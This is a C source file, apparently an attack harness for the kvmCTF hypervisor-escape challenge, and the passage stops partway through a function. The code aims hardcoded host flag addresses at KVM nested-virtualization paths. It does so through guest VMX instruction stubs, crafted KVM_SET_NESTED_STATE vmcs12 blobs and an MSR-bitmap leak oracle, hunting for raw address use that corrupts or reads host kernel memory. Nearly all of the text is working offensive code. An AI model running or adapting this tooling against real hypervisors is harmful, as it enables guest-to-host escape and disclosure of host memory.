/*
 * flagstab v1.1 - kvmCTF directed write_flag/read_flag hail-mary.
 *
 * RATIONALE (Session 21t): flaghunt v2 swept the hypercall ABI and returned
 * 0 anomalies. This tool does the OPPOSITE of the kvmfuzz storm: instead of
 * random bytes, it aims the exact flag addresses (host VA + PA) at every
 * host-side KVM path that CONSUMES an address, and checks the flag oracle
 * (VMCALL rax=100, rax != -1 means the write_flag check passed) after every
 * single probe. If ANY path anywhere in the nesting chain
 * (guest-kvm 6.1 nVMX handlers OR host KVM 6.18 nested code) uses an
 * attacker-supplied address raw - without GPA->HPA translation - a probe
 * lands on the flag page and the oracle fires. That is the "get lucky
 * outside the storm" shot.
 *
 * PHASES
 *   A  Oracle calibration: userspace VMCALL nr=100 + a control nr, baseline.
 *   B  Directed VMX instruction stubs executed by a minimal real-mode inner
 *      VM (N2) with VMX exposed via KVM_SET_CPUID2 and CR4.VMXE set:
 *      VMXON / VMCLEAR / VMPTRLD / VMPTRST / VMWRITE / VMREAD / INVEPT /
 *      INVVPID / VMFUNC / VMLAUNCH, each with operands = W_PA / R_PA /
 *      W_VA / R_VA plus TWO CONTROLS (a valid in-region GPA and a dead
 *      out-of-region GPA). Any behavior difference between a flag value and
 *      BOTH controls is printed as [!] DIFF - that is a raw-use signal.
 *   C  Directed KVM_SET_NESTED_STATE: crafted vmcs12 (exact host-6.18
 *      vmcs12.h offsets, frozen by KVM migration compatibility) with every
 *      address-bearing field aimed at the flag PAs, then KVM_RUN into
 *      nested. Uniform and crafted variants; flag variants vs dead/valid
 *      controls; DIFF detector identical to Phase B.
 *   D  MSR-bitmap read oracle: crafted vmcs12 with msr_bitmap = R_PA and
 *      "use MSR bitmaps" set; if any layer maps the RAW field as a host
 *      physical address, bitmap bytes 0..7 alias the read_flag qword, and
 *      N2 WRMSR 0..63 leaks the flag bits via intercept-vs-passthrough
 *      behavior. Per-MSR exit/rip/rax recorded; non-uniform pattern is
 *      printed as [!] MSRPATTERN.
 *
 * Every probe ends with oracle_check(): userspace VMCALL nr=100; any rax
 * other than the calibrated baseline (expected -1 / -ENOSYS) is shouted as
 * [!!!] FLAGPASS. Placeholder (0xdeadbeef41424344) or printable-qword
 * returns from any register are shouted too (read_flag leak).
 *
 * INTERPRETATION
 *   grep '!!!'  flagstab.log   -> oracle pass / placeholder / flag-shaped
 *   grep '\[!\]' flagstab.log  -> flag-vs-control DIFFs (raw-use signals)
 *   grep MSRPATTERN            -> read-oracle bit leaks
 *   A [!] DIFF means the flag value took a different code path than the
 *   dead control: rerun flagstab to confirm it is deterministic, then
 *   minimize to the single (phase, insn, value) triple. A session crash
 *   during a specific probe is ALSO a finding signal: note the last
 *   printed probe line before the crash.
 *
 * Usage: ./flagstab | tee flagstab.log
 */

#include <errno.h>
#include <setjmp.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>
#include <fcntl.h>

/* ---------------- flag intel ---------------- */

static uint64_t W_VA   = 0xffffffff82820c60ULL; /* write flag, host VA   */
static uint64_t R_VA   = 0xffffffff82d817a0ULL; /* read flag, host VA    */
static uint64_t W_PA   = 0x5e20c60ULL;         /* write flag, host PA   */
static uint64_t R_PA   = 0x63817a0ULL;          /* read flag, host PA    */
static const uint64_t PLACEHOLDER = 0xdeadbeef41424344ULL;
/* page-granular bases: VMX pointers (VMXON/VMCS/EPT) are page-granular,
 * and 0x5e20c60 lives at offset 0xc60 of host page 0x5e2000, while
 * 0x63817a0 sits at offset 0x7a0 of host page 0x638000. If ANY layer
 * uses one of these raw as a VMCS/EPT base, host-side field writes at
 * those offsets clobber the flag qwords directly. */
static uint64_t W_PAGE = 0x5e2000ULL;
static uint64_t R_PAGE = 0x638000ULL;
/* controls: VALID is inside the registered region (GPA 0x1000..0x3fff),
 * DEAD is out-of-region, not flag-shaped. If a flag value behaves like
 * VALID -> the address was accepted as raw. If it behaves like neither,
 * it hit a third path. Both are DIFFs. */
static const uint64_t CTL_VALID = 0x1000ULL;
static const uint64_t CTL_DEAD  = 0xdead000ULL;

static int g_anomalies;

/* ---------------- UAPI (v6.18.y, verbatim subset) ---------------- */

#define KVMIO 0xAE
#define KVM_API_VERSION 12
#define KVM_GET_API_VERSION      _IO(KVMIO, 0x00)
#define KVM_CREATE_VM            _IO(KVMIO, 0x01)
#define KVM_GET_VCPU_MMAP_SIZE   _IO(KVMIO, 0x04)
#define KVM_CREATE_VCPU          _IO(KVMIO, 0x41)
#define KVM_SET_USER_MEMORY_REGION _IOW(KVMIO, 0x46, struct kvm_userspace_memory_region)
#define KVM_RUN                 _IO(KVMIO, 0x80)
#define KVM_GET_REGS            _IOR(KVMIO, 0x81, struct kvm_regs)
#define KVM_SET_REGS            _IOW(KVMIO, 0x82, struct kvm_regs)
#define KVM_GET_SREGS           _IOR(KVMIO, 0x83, struct kvm_sregs)
#define KVM_SET_SREGS           _IOW(KVMIO, 0x84, struct kvm_sregs)
#define KVM_SET_CPUID2          _IOW(KVMIO, 0x90, struct kvm_cpuid2)
#define KVM_SET_NESTED_STATE    _IOW(KVMIO, 0xbf, struct kvm_nested_state)

struct kvm_regs {
	uint64_t rax, rbx, rcx, rdx;
	uint64_t rsi, rdi, rsp, rbp;
	uint64_t r8, r9, r10, r11;
	uint64_t r12, r13, r14, r15;
	uint64_t rip, rflags;
};

struct kvm_segment {
	uint64_t base;
	uint32_t limit;
	uint16_t selector;
	uint8_t type;
	uint8_t present, dpl, db, s, l, g, avl;
	uint8_t unusable;
	uint8_t padding;
};

struct kvm_dtable {
	uint64_t base;
	uint16_t limit;
	uint16_t padding[3];
};

struct kvm_sregs {
	struct kvm_segment cs, ds, es, fs, gs, ss;
	struct kvm_segment tr, ldt;
	struct kvm_dtable gdt, idt;
	uint64_t cr0, cr2, cr3, cr4;
	uint64_t cr8;
	uint64_t efer;
	uint64_t apic_base;
	uint64_t interrupt_bitmap[(256 + 63) / 64];
};

struct kvm_userspace_memory_region {
	uint32_t slot;
	uint32_t flags;
	uint64_t guest_phys_addr;
	uint64_t memory_size;
	uint64_t userspace_addr;
};

struct kvm_cpuid_entry2 {
	uint32_t function;
	uint32_t index;
	uint32_t flags;
	uint32_t eax;
	uint32_t ebx;
	uint32_t ecx;
	uint32_t edx;
	uint32_t padding[3];
};

struct kvm_cpuid2 {
	uint32_t nent;
	uint32_t padding;
	struct kvm_cpuid_entry2 entries[0];
};

#define KVM_STATE_NESTED_FORMAT_VMX      0
#define KVM_STATE_NESTED_GUEST_MODE      0x00000001
#define KVM_STATE_NESTED_RUN_PENDING    0x00000002
#define KVM_STATE_NESTED_EVMCS          0x00000004
#define KVM_STATE_NESTED_VMX_VMCS_SIZE  0x1000

struct kvm_vmx_nested_state_hdr {
	uint64_t vmxon_pa;
	uint64_t vmcs12_pa;
	struct {
		uint16_t flags;
	} smm;
	uint16_t pad;
	uint32_t flags;
	uint64_t preemption_timer_deadline;
};

struct kvm_vmx_nested_state_data {
	uint8_t vmcs12[KVM_STATE_NESTED_VMX_VMCS_SIZE];
	uint8_t shadow_vmcs12[KVM_STATE_NESTED_VMX_VMCS_SIZE];
};

struct kvm_nested_state {
	uint16_t flags;
	uint16_t format;
	uint32_t size;
	union {
		struct kvm_vmx_nested_state_hdr vmx;
		uint8_t pad[120];
	} hdr;
	union {
		struct kvm_vmx_nested_state_data vmx[0];
	} data;
};

/* x86 kvm_run prefix, exact 6.18.y layout:
 *   0:u8 request_interrupt_window  1:u8 immediate_exit  2..7: pad
 *   8:u32 exit_reason               12:u8 ready  13:u8 if_flag  14:u16 flags
 *  16:u64 cr8   24:u64 apic_base   32: hypercall union */
struct kvm_run_x86 {
	uint8_t request_interrupt_window;
	uint8_t immediate_exit;
	uint8_t padding1[6];
	uint32_t exit_reason;
	uint8_t ready_for_interrupt_injection;
	uint8_t if_flag;
	uint16_t flags;
	uint64_t cr8;
	uint64_t apic_base;
	uint64_t hc_nr;
	uint64_t hc_args[6];
	uint64_t hc_ret;
	uint64_t hc_flags;
};

#define KVM_EXIT_UNKNOWN      0
#define KVM_EXIT_EXCEPTION    1
#define KVM_EXIT_IO          2
#define KVM_EXIT_HYPERCALL   3
#define KVM_EXIT_DEBUG       4
#define KVM_EXIT_HLT         5
#define KVM_EXIT_MMIO        6
#define KVM_EXIT_SHUTDOWN    8
#define KVM_EXIT_FAIL_ENTRY  9
#define KVM_EXIT_INTR        10
#define KVM_EXIT_INTERNAL_ERROR 17
#define KVM_EXIT_SYSTEM_EVENT 24

/* ---------------- vmcs12 layout (host 6.18 vmcs12.h CHECK_OFFSET table,
 * frozen across KVM versions for migration compatibility) ---------------- */

#define VMCS12_REVISION            0x11e57ed0
#define V12_IO_BITMAP_A            40
#define V12_IO_BITMAP_B            48
#define V12_MSR_BITMAP             56
#define V12_VM_EXIT_MSR_STORE_ADDR 64
#define V12_VM_EXIT_MSR_LOAD_ADDR  72
#define V12_VM_ENTRY_MSR_LOAD_ADDR 80
#define V12_TSC_OFFSET             88
#define V12_VIRTUAL_APIC_PAGE_ADDR  96
#define V12_APIC_ACCESS_ADDR       104
#define V12_POSTED_INTR_DESC_ADDR  112
#define V12_EPT_POINTER            120
#define V12_EOI_EXIT_BITMAP0       128
#define V12_GUEST_PHYSICAL_ADDRESS 168
#define V12_VMCS_LINK_POINTER      176
#define V12_VMREAD_BITMAP          280
#define V12_VMWRITE_BITMAP        288
#define V12_VM_FUNCTION_CONTROL   296
#define V12_EPTP_LIST_ADDRESS     304
#define V12_PML_ADDRESS           312
#define V12_ENCLS_EXITING_BITMAP  320
#define V12_TSC_MULTIPLIER        328
#define V12_CR0_GUEST_HOST_MASK   344
#define V12_CR4_GUEST_HOST_MASK   352
#define V12_CR0_READ_SHADOW       360
#define V12_CR4_READ_SHADOW       368
#define V12_GUEST_CR0             424
#define V12_GUEST_CR3             432
#define V12_GUEST_CR4             440
#define V12_GUEST_RSP             536
#define V12_GUEST_RIP             544
#define V12_GUEST_RFLAGS          552
#define V12_PIN_BASED_VM_EXEC_CONTROL   744
#define V12_CPU_BASED_VM_EXEC_CONTROL   748
#define V12_EXCEPTION_BITMAP           752
#define V12_VM_EXIT_CONTROLS           768
#define V12_VM_ENTRY_CONTROLS         780
#define V12_SECONDARY_VM_EXEC_CONTROL 804
#define V12_GUEST_CS_LIMIT             844
#define V12_GUEST_ES_AR_BYTES          880
#define V12_GUEST_CS_AR_BYTES          884
#define V12_GUEST_SS_AR_BYTES          888
#define V12_GUEST_DS_AR_BYTES          892
#define V12_GUEST_LDTR_AR_BYTES        904
#define V12_GUEST_TR_AR_BYTES          908
#define V12_GUEST_CS_SELECTOR          966

/* ---------------- helpers ---------------- */

static const char *exit_name(uint32_t r)
{
	switch (r) {
	case KVM_EXIT_UNKNOWN: return "UNKNOWN";
	case KVM_EXIT_EXCEPTION: return "EXCEPTION";
	case KVM_EXIT_IO: return "IO";
	case KVM_EXIT_HYPERCALL: return "HYPERCALL";
	case KVM_EXIT_HLT: return "HLT";
	case KVM_EXIT_MMIO: return "MMIO";
	case KVM_EXIT_SHUTDOWN: return "SHUTDOWN";
	case KVM_EXIT_FAIL_ENTRY: return "FAIL_ENTRY";
	case KVM_EXIT_INTR: return "INTR";
	case KVM_EXIT_INTERNAL_ERROR: return "INTERNAL_ERROR";
	case KVM_EXIT_SYSTEM_EVENT: return "SYSTEM_EVENT";
	default: return "?";
	}
}

static int printable8(uint64_t v)
{
	for (int i = 0; i < 8; i++) {
		uint8_t b = (v >> (i * 8)) & 0xff;
		if (b < 0x20 || b > 0x7e)
			return 0;
	}
	return 1;
}

static void shout_reg(const char *ctx, const char *reg, uint64_t v)
{
	if (v == PLACEHOLDER) {
		printf("[!!!] %s: reg %s returned the PLACEHOLDER "
		       "0xdeadbeef41424344 - handler READ write_flag\n",
		       ctx, reg);
		g_anomalies++;
	}
	if (printable8(v)) {
		printf("[!!!] %s: FLAGSHAPED reg %s = 0x%016llx "
		       "(%c%c%c%c%c%c%c%c)\n", ctx, reg,
		       (unsigned long long)v,
		       (int)((v >> 0) & 0xff), (int)((v >> 8) & 0xff),
		       (int)((v >> 16) & 0xff), (int)((v >> 24) & 0xff),
		       (int)((v >> 32) & 0xff), (int)((v >> 40) & 0xff),
		       (int)((v >> 48) & 0xff), (int)((v >> 56) & 0xff));
		g_anomalies++;
	}
}

static void shout_regs(const char *ctx, const uint64_t *v)
{
	static const char *nm[10] = { "rax","rbx","rcx","rdx","rsi","rdi",
				      "r8","r9","r10","r11" };
	for (int i = 0; i < 10; i++)
		shout_reg(ctx, nm[i], v[i]);
}

/* ---------------- Phase A: userspace VMCALL oracle ---------------- */

struct hc {
	uint64_t rax, rbx, rcx, rdx, rsi, rdi, r8, r9, r10, r11;
};

static jmp_buf ill_jmp;
static volatile sig_atomic_t ill_hit;

static void on_ill(int sig)
{
	(void)sig;
	ill_hit = 1;
	siglongjmp(ill_jmp, 1);
}

static void vmcall_userspace(struct hc *io)
{
	register uint64_t r8 asm("r8") = io->r8;
	register uint64_t r9 asm("r9") = io->r9;
	register uint64_t r10 asm("r10") = io->r10;
	register uint64_t r11 asm("r11") = io->r11;

	asm volatile("vmcall"
		     : "+a"(io->rax), "+b"(io->rbx), "+c"(io->rcx),
		       "+d"(io->rdx), "+S"(io->rsi), "+D"(io->rdi),
		       "+r"(r8), "+r"(r9), "+r"(r10), "+r"(r11)
		     :
		     : "memory", "cc");
	io->r8 = r8; io->r9 = r9; io->r10 = r10; io->r11 = r11;
}

static struct hc hc_probe(uint64_t nr)
{
	struct hc io = { nr, 0, 0, 0, 0, 0, 0, 0, 0, 0 };
	vmcall_userspace(&io);
	return io;
}

static uint64_t g_oracle_baseline = 0xffffffffffffffffULL;
static int g_oracle_dead;   /* 1 if VMCALL cannot be executed here */

/* Check the flag oracle. Prints and counts on any non-baseline return. */
static void oracle_check(const char *ctx)
{
	struct hc c;

	if (g_oracle_dead)
		return;
	c = hc_probe(100);
	if (c.rax != g_oracle_baseline || c.rbx || c.rcx || c.rdx) {
		printf("[!!!] %s: FLAGPASS VMCALL(100) rax=0x%016llx "
		       "(baseline 0x%016llx) rbx=0x%016llx rcx=0x%016llx "
		       "rdx=0x%016llx\n", ctx,
		       (unsigned long long)c.rax,
		       (unsigned long long)g_oracle_baseline,
		       (unsigned long long)c.rbx,
		       (unsigned long long)c.rcx,
		       (unsigned long long)c.rdx);
		g_anomalies++;
		shout_regs(ctx, (const uint64_t *)&c);
	}
}

/* ---------------- L1 harness (minimal real-mode inner VM) ---------------- */

static int g_kvm_fd = -1, g_vm_fd = -1, g_vcpu_fd = -1;
static struct kvm_run_x86 *g_run;
static uint8_t *g_ram;               /* GPA 0x1000..0x3fff == g_ram[0..0x2fff] */
static int g_vcpu_mmap_sz;
static jmp_buf run_jmp;
static volatile sig_atomic_t run_tmo;
static int g_l1_dead;   /* /dev/kvm unusable here: skip all L1 probes */

static void on_alarm(int sig)
{
	(void)sig;
	run_tmo = 1;
	siglongjmp(run_jmp, 1);
}

static void seg_set(struct kvm_segment *s, int code)
{
	memset(s, 0, sizeof(*s));
	s->base = 0;
	s->limit = 0xffff;
	s->selector = 0;
	s->type = code ? 11 : 3;
	s->present = 1;
	s->dpl = 0;
	s->db = 0;
	s->s = 1;
}

static void l1_close(void)
{
	if (g_vcpu_fd >= 0) { close(g_vcpu_fd); g_vcpu_fd = -1; }
	if (g_vm_fd >= 0) { close(g_vm_fd); g_vm_fd = -1; }
	g_run = NULL;
}

/* Create a fresh VM+vCPU, region GPA 0x1000..0x3fff, real-mode sregs with
 * CR4.VMXE set, CPUID exposing VMX (leaf 1 ECX bit 5). Returns 0/-1. */
static int l1_fresh(void)
{
	struct kvm_userspace_memory_region region;
	struct kvm_sregs sr;
	struct kvm_cpuid2 *cp;
	int r;

	if (g_kvm_fd < 0) {
		g_kvm_fd = open("/dev/kvm", O_RDWR);
		if (g_kvm_fd < 0) {
			printf("[L1] open /dev/kvm: %s\n", strerror(errno));
			return -1;
		}
		g_vcpu_mmap_sz = ioctl(g_kvm_fd, KVM_GET_VCPU_MMAP_SIZE);
		if (g_vcpu_mmap_sz <= 0) {
			printf("[L1] GET_VCPU_MMAP_SIZE: %s\n",
			       strerror(errno));
			return -1;
		}
	}
	if (!g_ram) {
		g_ram = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE,
			     MAP_SHARED | MAP_ANONYMOUS, -1, 0);
		if (g_ram == MAP_FAILED) {
			printf("[L1] ram mmap: %s\n", strerror(errno));
			return -1;
		}
	}
	l1_close();

	if (g_l1_dead)
		return -1;
	g_vm_fd = ioctl(g_kvm_fd, KVM_CREATE_VM, 0);
	if (g_vm_fd < 0) {
		printf("[L1] KVM_CREATE_VM: %s - /dev/kvm unusable; "
		       "skipping all L1 probes\n", strerror(errno));
		g_l1_dead = 1;
		return -1;
	}
	memset(&region, 0, sizeof(region));
	region.slot = 0;
	region.guest_phys_addr = 0x1000;
	region.memory_size = 0x3000;
	region.userspace_addr = (uint64_t)(uintptr_t)g_ram;
	if (ioctl(g_vm_fd, KVM_SET_USER_MEMORY_REGION, &region) < 0) {
		printf("[L1] SET_USER_MEMORY_REGION: %s\n", strerror(errno));
		l1_close();
		return -1;
	}
	g_vcpu_fd = ioctl(g_vm_fd, KVM_CREATE_VCPU, 0);
	if (g_vcpu_fd < 0) {
		printf("[L1] KVM_CREATE_VCPU: %s\n", strerror(errno));
		l1_close();
		return -1;
	}
	g_run = mmap(NULL, (size_t)g_vcpu_mmap_sz, PROT_READ | PROT_WRITE,
		     MAP_SHARED, g_vcpu_fd, 0);
	if (g_run == MAP_FAILED) {
		printf("[L1] kvm_run mmap: %s\n", strerror(errno));
		l1_close();
		return -1;
	}

	/* CPUID: leaf 0 (max leaf 1) + leaf 1 with ECX bit 5 (VMX) set. */
	cp = calloc(1, 8 + 2 * sizeof(struct kvm_cpuid_entry2));
	if (!cp) {
		l1_close();
		return -1;
	}
	cp->nent = 2;
	cp->entries[0].function = 0;
	cp->entries[0].eax = 1;                 /* max basic leaf = 1 */
	cp->entries[0].ebx = 0x756e6547;        /* "GenuineIntel" */
	cp->entries[0].ecx = 0x6c65746e;
	cp->entries[0].edx = 0x49656e69;
	cp->entries[1].function = 1;
	cp->entries[1].eax = 0x000606a0;
	cp->entries[1].ecx = 0x20;              /* bit 5: VMX */
	cp->entries[1].edx = 0x0f8bfbff;
	r = ioctl(g_vcpu_fd, KVM_SET_CPUID2, cp);
	free(cp);
	if (r < 0)
		printf("[L1] KVM_SET_CPUID2: %s "
		       "(VMX exposure filtered; Phase B will be #UD)\n",
		       strerror(errno));

	/* real-mode sregs, CR4.VMXE (bit 13) set */
	memset(&sr, 0, sizeof(sr));
	seg_set(&sr.cs, 1);
	seg_set(&sr.ds, 0); seg_set(&sr.es, 0); seg_set(&sr.fs, 0);
	seg_set(&sr.gs, 0); seg_set(&sr.ss, 0);
	sr.tr.unusable = 1; sr.ldt.unusable = 1;
	sr.gdt.base = 0; sr.gdt.limit = 0;
	sr.idt.base = 0; sr.idt.limit = 0;
	sr.cr0 = 0x10;          /* ET only: real mode, PE=0 */
	sr.cr4 = 0x2000;         /* VMXE */
	sr.efer = 0;
	sr.apic_base = 0xfee00000;
	if (ioctl(g_vcpu_fd, KVM_SET_SREGS, &sr) < 0) {
		printf("[L1] KVM_SET_SREGS (VMXE): %s\n", strerror(errno));
		l1_close();
		return -1;
	}
	return 0;
}

/* Run the vCPU once with the given regs. Fills out exit_reason and regs.
 * exit_reason = 0xffffffff on timeout. Returns 0 on KVM_RUN success. */
static int l1_run(struct kvm_regs *r, uint32_t *exit_out)
{
	int ret;

	if (ioctl(g_vcpu_fd, KVM_SET_REGS, r) < 0) {
		printf("[L1] SET_REGS: %s\n", strerror(errno));
		*exit_out = 0xfffffffe;
		return -1;
	}
	run_tmo = 0;
	alarm(3);
	if (sigsetjmp(run_jmp, 1) == 0) {
		ret = ioctl(g_vcpu_fd, KVM_RUN, NULL);
		alarm(0);
		if (ret < 0 && errno == EINTR) {
			*exit_out = 0xffffffff;
			return 0;
		}
		if (ret < 0) {
			printf("[L1] KVM_RUN: %s\n", strerror(errno));
			*exit_out = 0xfffffffd;
			return -1;
		}
	} else {
		alarm(0);
		*exit_out = 0xffffffff;
		return 0;
	}
	*exit_out = g_run->exit_reason;
	if (ioctl(g_vcpu_fd, KVM_GET_REGS, r) < 0) {
		printf("[L1] GET_REGS: %s\n", strerror(errno));
		return -1;
	}
	return 0;
}

/* ---------------- Phase B: directed VMX instruction stubs ---------------- */

enum op_kind { OP_PTR, OP_FIELD, OP_NONE };

struct vmx_stub {
	const char *name;
	enum op_kind kind;
	int len;                 /* instruction length in bytes */
	uint8_t insn[8];         /* disp32 patched at [len-4] at run time */
	uint64_t rax_set;        /* preset RAX (if !rax_set_rsv) */
	int rax_set_rsv;         /* 1: preset RAX = probe value */
	uint64_t rcx_set;        /* preset RCX (if !rcx_set_rsv) */
	int rcx_set_rsv;         /* 1: preset RCX = probe value */
};

/* Instruction placed at page offset 0x10 (GPA 0x1010); operand slot at page
 * offset 0x00 (GPA 0x1000), 16 bytes reserved; disp32 = 0x1000-(0x1010+len),
 * patched in b_stub. VMfail falls through to the byte right after the
 * instruction, where b_stub places the hlt. Operand sits BEFORE the
 * instruction, so fall-through never executes operand bytes. */

static const struct vmx_stub stubs[] = {
	/* VMCLEAR m64            : 66 0F C7 /6  [rip+d32] */
	{ "vmclear",  OP_PTR,   8, {0x66,0x0f,0xc7,0x35,0,0,0,0}, 0, 0, 0, 0 },
	/* VMPTRLD m64            : 0F C7 /6   [rip+d32] */
	{ "vmptrld",  OP_PTR,   7, {0x0f,0xc7,0x35,0,0,0,0,0},    0, 0, 0, 0 },
	/* VMXON m64              : F3 0F C7 /6 [rip+d32] */
	{ "vmxon",    OP_PTR,   8, {0xf3,0x0f,0xc7,0x35,0,0,0,0}, 0, 0, 0, 0 },
	/* VMPTRST m64            : 0F C7 /7  [rip+d32] */
	{ "vmptrst",  OP_PTR,   7, {0x0f,0xc7,0x3d,0,0,0,0,0},    0, 0, 0, 0 },
	/* VMWRITE [rip+d32], rax : 0F 79 /r (mem = field enc, rax = value) */
	{ "vmwrite",  OP_FIELD, 7, {0x0f,0x79,0x05,0,0,0,0,0},    0, 1, 0, 0 },
	/* VMREAD rax, [rip+d32]  : 0F 78 /r (mem = field enc, rax receives) */
	{ "vmread",   OP_FIELD, 7, {0x0f,0x78,0x05,0,0,0,0,0},    0, 0, 0, 0 },
	/* INVEPT rax, m128       : 66 0F 38 80 /r (rax = type 2) */
	{ "invept",   OP_PTR,   8, {0x66,0x0f,0x38,0x80,0x05,0,0,0}, 2, 0, 0, 0 },
	/* INVVPID rax, m128      : 66 0F 38 81 /r (rax = type 1) */
	{ "invvpid",  OP_PTR,   8, {0x66,0x0f,0x38,0x81,0x05,0,0,0}, 1, 0, 0, 0 },
	/* VMFUNC (eax=0, ecx=0)  : 0F 01 D4 */
	{ "vmfunc",   OP_NONE,  3, {0x0f,0x01,0xd4,0,0,0,0,0},    0, 0, 0, 1 },
	/* VMLAUNCH               : 0F 01 C2 */
	{ "vmlaunch", OP_NONE,  3, {0x0f,0x01,0xc2,0,0,0,0,0},    0, 0, 0, 0 },
};

#define NSTUBS (int)(sizeof(stubs) / sizeof(stubs[0]))
#define NVALS  6

static const char *val_names[NVALS] = {
	"W_PA", "W_PAGE", "R_PAGE", "W_VA", "CTL_VALID", "CTL_DEAD"
};

struct b_result {
	uint32_t exit;
	uint64_t rax, rflags, rip;
	int tmo;
};

static struct b_result b_res[NSTUBS][NVALS];

static void b_stub(int si, int vi)
{
	const struct vmx_stub *st = &stubs[si];
	uint64_t val = (vi == 0) ? W_PA : (vi == 1) ? W_PAGE :
		       (vi == 2) ? R_PAGE : (vi == 3) ? W_VA :
		       (vi == 4) ? CTL_VALID : CTL_DEAD;
	struct kvm_regs r;
	uint32_t ex = 0;
	int32_t disp;
	int ret;

	if (l1_fresh() < 0) {
		printf("[B] /dev/kvm unavailable; Phase B skipped\n");
		return;
	}

	/* operand slot (16 bytes) at page offset 0 */
	memset(g_ram, 0, 0x20);
	if (st->kind == OP_FIELD) {
		/* VMCS field encoding probes: even values use
		 * GUEST_PHYSICAL_ADDRESS (0x2400); odd values use an
		 * out-of-range encoding (bounds/nospec path). */
		uint64_t f = (vi & 1) ? 0xffffffffULL : 0x2400ULL;
		memcpy(g_ram, &f, 8);
	} else {
		memcpy(g_ram, &val, 8);
		/* m128 second qword = 0 already */
	}

	/* instruction at page offset 0x10 (GPA 0x1010) */
	memcpy(g_ram + 0x10, st->insn, (size_t)st->len);
	if (st->kind != OP_NONE) {
		disp = 0x1000 - (0x1010 + st->len);
		memcpy(g_ram + 0x10 + st->len - 4, &disp, 4);
	}
	g_ram[0x10 + st->len] = 0xf4;            /* hlt */

	memset(&r, 0, sizeof(r));
	r.rax = st->rax_set_rsv ? val : st->rax_set;
	r.rcx = st->rcx_set_rsv ? val : st->rcx_set;
	r.rip = 0x1010;
	r.rsp = 0x3800;
	r.rflags = 0x2;

	ret = l1_run(&r, &ex);
	b_res[si][vi].exit = ex;
	b_res[si][vi].rax = r.rax;
	b_res[si][vi].rflags = r.rflags;
	b_res[si][vi].rip = r.rip;
	b_res[si][vi].tmo = (ex == 0xffffffff);

	printf("[B] %-8s %-9s val=0x%016llx -> exit=%s(%u) rip=0x%llx "
	       "rax=0x%016llx rflags=0x%llx%s\n",
	       st->name, val_names[vi], (unsigned long long)val,
	       b_res[si][vi].tmo ? "TIMEOUT" : exit_name(ex), ex,
	       (unsigned long long)r.rip,
	       (unsigned long long)r.rax,
	       (unsigned long long)r.rflags,
	       ret < 0 ? " (run err)" : "");

	if (!b_res[si][vi].tmo) {
		uint64_t sh[10] = { r.rax, r.rbx, r.rcx, r.rdx, r.rsi,
				    r.rdi, r.r8, r.r9, r.r10, r.r11 };
		shout_regs("B", sh);
	}

	l1_close();
	oracle_check("B");
}

static void phase_b(void)
{
	printf("=== PHASE B: directed VMX stubs, operands = flag addresses ===\n");

	for (int si = 0; si < NSTUBS; si++)
		for (int vi = 0; vi < NVALS; vi++)
			b_stub(si, vi);

	/* DIFF detector: flag values vs BOTH controls.
	 * - differs from BOTH  -> flag value took a third path
	 * - differs from DEAD but matches VALID -> the flag address was
	 *   ACCEPTED (used raw / mapped) - the raw-use jackpot signal */
	printf("[B] DIFF scan (flag behavior vs CTL_VALID and CTL_DEAD)\n");
	for (int si = 0; si < NSTUBS; si++) {
		for (int vi = 0; vi < 4; vi++) {
			struct b_result *f = &b_res[si][vi];
			struct b_result *cv = &b_res[si][4];
			struct b_result *cd = &b_res[si][5];
			int diff_v = (f->exit != cv->exit) || f->tmo != cv->tmo;
			int diff_d = (f->exit != cd->exit) || f->tmo != cd->tmo;
			if (diff_v && diff_d) {
				printf("[!] DIFF %s %s: exit=%u rax=0x%016llx "
				       "differs from BOTH VALID(exit=%u) and "
				       "DEAD(exit=%u) - third path\n",
				       stubs[si].name, val_names[vi],
				       f->exit, (unsigned long long)f->rax,
				       cv->exit, cd->exit);
				g_anomalies++;
			} else if (!diff_v && diff_d) {
				printf("[!] DIFF %s %s: behaves like CTL_VALID "
				       "- flag address ACCEPTED (raw use): "
				       "exit=%u rax=0x%016llx\n",
				       stubs[si].name, val_names[vi],
				       f->exit, (unsigned long long)f->rax);
				g_anomalies++;
			}
		}
	}
	printf("=== PHASE B COMPLETE ===\n");
}

/* ---------------- Phase C: directed KVM_SET_NESTED_STATE ---------------- */

static void w64(uint8_t *b, unsigned off, uint64_t v) { memcpy(b + off, &v, 8); }
static void w32(uint8_t *b, unsigned off, uint32_t v) { memcpy(b + off, &v, 4); }
static void w16(uint8_t *b, unsigned off, uint16_t v) { memcpy(b + off, &v, 2); }

/* Craft a "plausible real-mode L2" vmcs12 with every address-bearing field
 * set to addr. msr_bits: if nonzero, set "use MSR bitmaps" and put
 * msr_bitmap = msr_bits. Returns the 0x1000-byte blob. */
static void craft_vmcs12(uint8_t *blob, uint64_t addr, uint64_t msr_bits)
{
	memset(blob, 0, KVM_STATE_NESTED_VMX_VMCS_SIZE);
	w32(blob, 0, VMCS12_REVISION);
	w32(blob, 8, 0);                              /* launch_state */

	w64(blob, V12_IO_BITMAP_A, addr);
	w64(blob, V12_IO_BITMAP_B, addr);
	w64(blob, V12_MSR_BITMAP, msr_bits ? msr_bits : addr);
	w64(blob, V12_VM_EXIT_MSR_STORE_ADDR, addr);
	w64(blob, V12_VM_EXIT_MSR_LOAD_ADDR, addr);
	w64(blob, V12_VM_ENTRY_MSR_LOAD_ADDR, addr);
	w64(blob, V12_TSC_OFFSET, 0);
	w64(blob, V12_VIRTUAL_APIC_PAGE_ADDR, addr);
	w64(blob, V12_APIC_ACCESS_ADDR, addr);
	w64(blob, V12_POSTED_INTR_DESC_ADDR, addr);
	w64(blob, V12_EPT_POINTER, addr);
	w64(blob, V12_EOI_EXIT_BITMAP0, addr);
	w64(blob, V12_VMREAD_BITMAP, addr);
	w64(blob, V12_VMWRITE_BITMAP, addr);
	w64(blob, V12_EPTP_LIST_ADDRESS, addr);
	w64(blob, V12_PML_ADDRESS, addr);
	w64(blob, V12_ENCLS_EXITING_BITMAP, addr);

	w64(blob, V12_GUEST_PHYSICAL_ADDRESS, 0);
	w64(blob, V12_VMCS_LINK_POINTER, 0xffffffffffffffffULL);

	w64(blob, V12_CR0_GUEST_HOST_MASK, 0);
	w64(blob, V12_CR4_GUEST_HOST_MASK, 0);
	w64(blob, V12_CR0_READ_SHADOW, 0x10);
	w64(blob, V12_CR4_READ_SHADOW, 0);
	w64(blob, V12_GUEST_CR0, 0x10);              /* real mode, ET */
